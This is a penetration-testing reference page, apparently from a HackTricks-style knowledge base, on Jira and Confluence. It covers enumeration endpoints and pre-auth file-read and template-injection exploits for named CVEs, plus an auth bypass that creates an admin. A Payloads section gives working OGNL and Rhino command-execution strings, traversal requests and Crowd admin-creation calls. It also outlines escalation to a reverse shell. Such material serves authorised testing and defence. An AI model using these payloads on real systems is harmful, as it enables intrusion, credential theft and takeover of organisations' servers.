# Jira & Confluence

`network-services-pentesting/pentesting-web/jira.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/jira.md)

> Atlassian Jira/Confluence fingerprinting and attack surface: unauthenticated permission/version/user enumeration, pre-auth file-read and template-injection RCEs, setup-reactivation auth bypass, and malicious/vulnerable plugins.

## Fire when you see (fingerprints)
- /rest/api/2/ or /rest/api/3/ endpoints respond
- /rest/api/2/mypermissions returns permission map
- /rest/api/2/serverInfo returns version, buildNumber, serverTitle
- /secure/ViewUserHover.jspa present
- /servicedesk/customer/user/login (Atlassian service desk)
- *.atlassian.net cloud domains
- /server-info.action, /setup/setupadministrator.action (Confluence)
- /template/aui/*.vm Velocity templates
- /download/resources/<plugin-key>/ and /s/<random>/_/ static resource prefixes
- DWR responses starting with 'allowScriptTagRemoting is false'


## Detection
- curl /rest/api/2/mypermissions | jq | grep -iB6 '"havePermission": true' — non-authenticated privileges = vuln
- GET /rest/api/2/serverInfo for version/buildNumber (verify anonymous access succeeds)
- GET /rest/api/2/user/picker?query=a — JSON with users/total/header and non-zero total = CVE-2019-3403 username enumeration
- GET /secure/ViewUserHover.jspa?username=admin — response containing user-hover-details = CVE-2020-14181, compare vs random name
- Web-resource traversal: curl --path-as-is a /download/resources/<key>/images/..::..::WEB-INF::web.xml and check for <web-app>...</web-app>
- CVE-2021-26086: /s/<random>/_/;/WEB-INF/web.xml 200 containing <web-app> and </web-app>
- CVE-2023-22515 reachability: GET /server-info.action unauthenticated


## Exploitation
- Unauthenticated privilege disclosure via mypermissions (permissions= param required since 2019-02-01)
- Username enumeration via user/picker (CVE-2019-3403) and ViewUserHover.jspa (CVE-2020-14181)
- CVE-2023-22527: unauth OGNL/template injection in Confluence text-inline.vm → RCE as confluence user (x-cmd response header)
- CVE-2023-22515: toggle setupComplete via POST /server-info.action, then POST /setup/setupadministrator.action to create a new admin (auth bypass)
- CVE-2024-21683: authenticated admin uploads crafted .lang language definition via Configure Code Macro → Rhino engine RCE
- Atlassian web-resource traversal (CVE-2026-21589): ..:: components (:: = escaped slash) to read WEB-INF files within the Tomcat context — unauthenticated file read
- CVE-2021-26086: ; path parameter after /s/<random>/_/ reads files like /WEB-INF/web.xml
- Vulnerable/backdoor plugins: reflected XSS in macro plugins; malicious plugin hides itself, exfiltrates attachments/pages, steals session tokens, OS command exec, reverse shell, DOM proxying into private network


## Escalation
- Pre-auth file read -> Crowd creds: read WEB-INF/classes/crowd.properties (application.name, plaintext application.password, Crowd URL); if Crowd reachable/IP-allowed, POST /crowd/rest/usermanagement/1/user then add to jira-administrators group
- Template/OGNL injection -> reverse shell (swap id for payload)
- Setup reactivation -> new admin account -> full admin
- Confluence Code Macro -> RCE -> reverse shell
- Malicious plugin -> session theft, data exfiltration, OS command exec, reverse shell


## Bypasses
- Crowd IP allowlisting can block the credential pivot
- File-read primitive cannot list directories or escape the Tomcat context (known filenames only)
- Bitbucket web.xml blocked -> use urlrewrite.xml instead
- DWR 'allowScriptTagRemoting is false' prefix does not prove authorization held — inspect callbacks


## Payloads
```
https://host/rest/api/2/mypermissions?permissions=BROWSE_PROJECTS,CREATE_ISSUES,ADMINISTER_PROJECTS
curl -X POST .../template/aui/text-inline.vm --data 'label=aaa%27%2b#request.get("KEY_velocity.struts2.context").internalGet("ognl").findValue(#parameters.poc[0],{})%2b%27&poc=@org.apache.struts2.ServletActionContext@getResponse().setHeader("x-cmd",(new+freemarker.template.utility.Execute()).exec({"id"}))'
curl --path-as-is 'https://jira.example/download/resources/jira.webresources:color-picker-popup/images/..::..::..::..::..::WEB-INF::web.xml'
curl --path-as-is 'https://jira.example/s/abc123/_/;/WEB-INF/web.xml'
Code Macro .lang: <token scope="normal">${"".getClass().forName("java.lang.Runtime").getRuntime().exec("id")}</token>
POST /crowd/rest/usermanagement/1/user  then  POST /crowd/rest/usermanagement/1/group/user/direct?groupname=jira-administrators
```


## Tools
- Jiraffe (0x48piraj)
- jira_scan (bcoles)
- nuclei templates CVE-2023-22527 / CVE-2019-3403 / CVE-2020-14181 / CVE-2021-26086
- Metasploit exploit/multi/http/atlassian_confluence_rce_cve_2024_21683
- watchTowr-vs-Atlassian-CVE-2026-21589.py
- XSS-Payloads/Confluence (cyllective)
- malfluence (cyllective)


## Notes
- Unauth or unexpected authed privileges in mypermissions are bounty-eligible findings.
- CVE-2023-22527 affects Confluence DC/Server 8.0.x-8.5.3 & 8.4.5; CVE-2023-22515 affects 8.0.0-8.5.1.
- watchTowr script disables TLS verification and sends three product-specific requests — verify its result against the actual response.
- Jira color-picker-popup resource maps images/ to /includes/jquery/plugins/colorpicker/images/; resource key/prefix differ in Confluence/Bitbucket.


## Related
- file-inclusion/ (path normalization)
- file-inclusion/#preserve-traversal-sequences-from-the-client
- web-api-pentesting.md
- CVE-2023-22527
- CVE-2023-22515
- CVE-2024-21683
- CVE-2026-21589
- CVE-2021-26086
- CVE-2019-3403
- CVE-2020-14181

